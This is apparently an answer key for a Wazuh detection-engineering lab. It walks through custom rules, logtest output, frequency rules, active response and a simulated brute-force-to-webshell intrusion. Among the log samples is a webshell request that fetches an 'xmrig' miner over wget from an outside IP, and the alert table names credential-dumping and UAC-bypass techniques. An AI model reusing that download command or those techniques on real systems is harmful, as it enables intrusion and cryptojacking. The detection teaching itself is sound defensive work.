# Solutions · 08 Wazuh: rules, logtest, active response and FIM

Counts below come from one `lab wazuh replay` of the scenario day. If you replayed twice, double them.

## 1. Dashboard tour
Level 12+ custom alerts from the replay:

| Rule | Level | What / where |
|---|---|---|
| 100110 | 12 | EXCEL.EXE started cmd.exe on WS-FIN-07 (the phishing macro) |
| 100111 | 14 | LSASS dumped with comsvcs.dll MiniDump on WS-FIN-07 (cmd.exe and rundll32 events → 2 alerts) |
| 100112 | 12 | Defender disabled / excluded via PowerShell on WS-FIN-07 |
| 100113 | 12 | Renamed PsExec `C:\Users\Public\pe.exe` on WS-FIN-07 |
| 100120 | 12 | ms-settings UAC bypass registry writes on WS-FIN-07 (2 values) |
| 100130 | 13 | rundll32 opened LSASS with 0x1FFFFF on WS-FIN-07 |
| 100141 | 13 | DNS tunnelling burst from SRV-FILE-01 (34 alerts) |
| 100150 | 12 | svc_bkp added to Domain Admins by m.reyes (DC01) |
| 100151 | 12 | Security log cleared on SRV-FILE-01 |
| 100210 | 12 | 10 webshell commands from 198.51.100.23 against WEB-01 |
| 40112 (built-in) | 12 | SSH failures followed by success, 198.51.100.23 → `deploy` |

`rule.mitre.id` / `.tactic` / `.technique` hold the ATT&CK mapping copied from the `<mitre>` element.
Note that Wazuh's built-in rules still say *Defense Evasion*: the ruleset lags ATT&CK v18+, where that
tactic was split into Stealth and Defense Impairment (module 11).

## 2. Levels
- **0** - no alert; used for parent/grouping rules and for silencing noise.
- **3-5** - low-value events (successful logins, single failures, info).
- **10** - "high importance": multiple failures, brute force; first level that pages someone here.
- **12+** - high-confidence attack activity; 15-16 are reserved for severe attacks.

The SOAR receives level ≥ 10: `<integration><level>10</level>` in
`stacks/wazuh/config/wazuh_cluster/wazuh_manager.conf`.

## 3. Read the custom rules
- **100100** - any event the JSON decoder produced that has a `win.system.channel` field: "this is a
  Windows event". Level 0 = no alert, it only exists to be a parent.
- **100101 / 100102** - children of 100100 that narrow it to the Sysmon and Security channels.
  Specific rules hang under these, so Wazuh only evaluates Sysmon rules for Sysmon events (faster, and no
  accidental matches on other channels).
- **100110** - child of 100101 (Sysmon), `eventID` must be exactly `1` (process create), `parentImage` must
  end in an Office binary, `image` must end in a shell/script host. All `<field>` conditions are ANDed.
  `type="pcre2"` with `(?i)` makes the regex case-insensitive. `$(win.system.computer)` in the description
  is replaced with the field value. `<mitre>` adds T1204.002 and T1566.001.

## 4. Frequency rules
100140 (level 5, long base32 label) fired **602** times and 100141 (level 13) fired **34** times:
602 + 34 = **636**, the number of DNS-tunnel queries. When the 20th matching event arrives within
120 s, *that* event is reported as 100141 instead of 100140, and the counter starts again. 636 queries ≈
34 bursts of ~19-20. The same 34 alerts reached the SOAR as one case, because the case groups them.

`same_field win.system.computer` makes the 20 events count per computer. Without it, 20 long-label
queries from 20 different hosts in two minutes would also fire, which is a different (and noisier) detection.

Cross-check in Splunk: the same 636 queries from the same host.
```spl
index=sysmon EventID=22 QueryName="*.t.exfil-dns.test"
| stats count by Computer Image
```
<!-- expect: SRV-FILE-01.meridian.local; 636 -->

## 5. No custom SSH rule needed
For 198.51.100.23: **5710** (attempt with a non-existent user), **5760** (authentication failed),
**5712** / **5763** (brute force: 8 failures in 120 s, level 10 - these trigger active response),
**5715** (authentication success) and **40112** "Multiple authentication failures followed by a success"
(level 12). 40112 is the one that matters: user **deploy**, `srcip` 198.51.100.23, `srcport` **51233**.

Writing your own rule for this would duplicate 40112. Always run the line through logtest first to see what
the built-in ruleset already does.

The same story in Splunk (411 failures, then one success):
```spl
index=linux sourcetype=linux_secure src=198.51.100.23
| stats count(eval(action="failure")) AS failures count(eval(action="success")) AS successes dc(user) AS users_tried values(user) AS users by src
```
<!-- expect: 198.51.100.23; 411; deploy -->

```spl
index=linux sourcetype=linux_secure "Accepted" src=198.51.100.23
| table _time user src src_port auth_method
```
<!-- expect: deploy; 51233; password -->

## 6. logtest
```powershell
.\lab wazuh logtest --file data\out\wazuh\nginx-access.log   # prints lines that reach level 5+
```
```python
from labctl.wazuh import logtest
web = '198.51.100.23 - - [09/Dec/2026:02:26:10 +0000] "GET /uploads/img.php?c=wget%20-q%20http%3A//203.0.113.80/xmrig%20-O%20/tmp/.x HTTP/1.1" 200 1174 "-" "python-requests/2.31.0"'
sudo = "Dec  9 02:08:43 web-01 sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cp /tmp/img.php /var/www/html/uploads/img.php"
print(logtest([web], location="/var/log/lab/nginx-access.log", log_format="apache")[0]["rule"]["id"])  # 100210
print(logtest([sudo])[0]["data"])
```
- Web line → decoder **web-accesslog**, fields `srcip=198.51.100.23`, `protocol=GET`, `id=200` (status),
  `url=/uploads/img.php?c=wget...` → rule **100210** (level 12).
- Sudo line → decoder **sudo**, fields `srcuser=deploy`, `dstuser=root`, `tty=pts/1`, `pwd=/home/deploy`,
  `command=/usr/bin/cp /tmp/img.php /var/www/html/uploads/img.php` → rule **5403** "First time user executed
  sudo" (level 4). Nothing flags the file going into the web root - that is task 7.

## 7. Rule 100230: sudo into the web root
```xml
<group name="soclab,student,">
  <rule id="100230" level="12">
    <if_sid>5402,5403</if_sid>
    <field name="command" type="pcre2">/var/www/html/</field>
    <description>sudo used by $(srcuser) to write into the web root: $(command)</description>
    <mitre><id>T1505.003</id></mitre>
    <group>web_attack,persistence,</group>
  </rule>
</group>
```
- Parents: 5402 (successful sudo to root) **and** 5403 (first time a user runs sudo) - the attacker's first
  sudo matches 5403, later ones 5402.
- `command` is the field the sudo decoder produced in task 6, so the rule needs no regex on the raw log.

Deploy and test:
```powershell
# add the group to detections\wazuh\local_rules.xml, then
.\lab wazuh rules            # copies the rules in, runs wazuh-analysisd -t, restarts the manager
.\.venv\Scripts\python -m pytest -q tests\test_detections.py -k wazuh   # XML well-formed, ids unique
```
```python
from labctl.wazuh import logtest
apt = "Dec  9 09:05:43 web-01 sudo:   mreyes : TTY=pts/0 ; PWD=/home/mreyes ; USER=root ; COMMAND=/usr/bin/apt-get upgrade -y nginx"
for out in logtest([sudo, apt]):
    print(out["rule"]["id"], out["rule"]["description"])
# expected: 100230 ... /var/www/html/uploads/img.php   and   5403 First time user executed sudo.
```
This rule was verified with `wazuh-logtest -U 100230:12:sudo` on a test manager: the attacker's line gives
100230, the admin's `apt-get` line stays on 5403.

## 8. Rule 100231: webshell used to download a payload
```xml
<rule id="100231" level="14">
  <if_sid>100210</if_sid>
  <url type="pcre2">c=(wget|curl)</url>
  <description>Webshell used to download a payload: $(url) from $(srcip)</description>
  <mitre><id>T1505.003</id><id>T1105</id></mitre>
  <group>web_attack,</group>
</rule>
```
After `lab wazuh rules`, logtest the 02:26:10 `wget` line → **100231**, and the 02:15:09 `c=id` line →
still **100210** (the child only wins when its own condition matches). Verified with
`wazuh-logtest -U 100231:14:web-accesslog` and `-U 100210:12:web-accesslog`.

The two requests in Splunk:
```spl
index=web clientip=198.51.100.23 (uri_query="c=wget*" OR uri_query="c=curl*" OR uri_query="c=id")
| table _time uri status useragent
```
<!-- expect: wget; xmrig; python-requests/2.31.0 -->

## 9. Active response in the replay
```xml
<active-response>
  <command>firewall-drop</command>
  <location>local</location>
  <rules_id>5712,5763</rules_id>
  <timeout>600</timeout>
</active-response>
```
When 5712 or 5763 fires, `firewall-drop` runs **where the event came from** (`local`). The replayed
auth.log is read by the manager itself, so it ran on `wazuh.manager` and blocked 198.51.100.23 there
(alert **651** "Host Blocked by firewall-drop Active Response"). Exactly 600 s later the manager logged
**652** "Host Unblocked". In a real deployment the event comes from the agent on WEB-01, so the block
happens on WEB-01.

## 10. Live lab
```powershell
.\lab wazuh attack
docker exec soclab-web01 iptables -S | findstr DROP
```
- attacker1's hydra run triggers 5760 → 5763 → active response on **web01-live**:
  `-A INPUT -s <attacker1 IP> -j DROP` (and the same for FORWARD), alert **651** with `agent.name: web01-live`
  and `data.srcip` = attacker1's container IP. hydra stalls: new connections time out. 600 s later **652**.
- attacker2 comes from a new IP, so it is not blocked, and logs in with the leaked password: **5715**
  (and 40112 if it follows failures). It writes a PHP file into `/var/www/html/uploads/`:
  FIM rule **554** "File added to the system" and the custom rule **100220** (level 12, "Webshell suspected:
  new script ... created in the web upload folder"). 100220 is level 12, so the integration posts it to the
  SOAR and a **web-attack** case opens (or joins an open one) when `lab soar` is running.
- Lesson: blocking the brute-forcer did not stop the attack. The password had already leaked, so the
  response must also reset the account and hunt for persistence.

## 11. Integration
Wazuh calls `custom-soclab-soar <alert_file> <api_key> <hook_url>` for every alert of level ≥ 10. The
Python script reads the alert JSON file and POSTs it **unchanged** to
`http://host.docker.internal:5000/webhook/wazuh`. On failure it writes one line to
`/var/ossec/logs/integrations.log` and exits quietly: an integration must never crash `integratord`. Alerts
raised while the SOAR is down are **not** re-sent, so for completeness you need a pull (e.g. query the
indexer) as well as push.
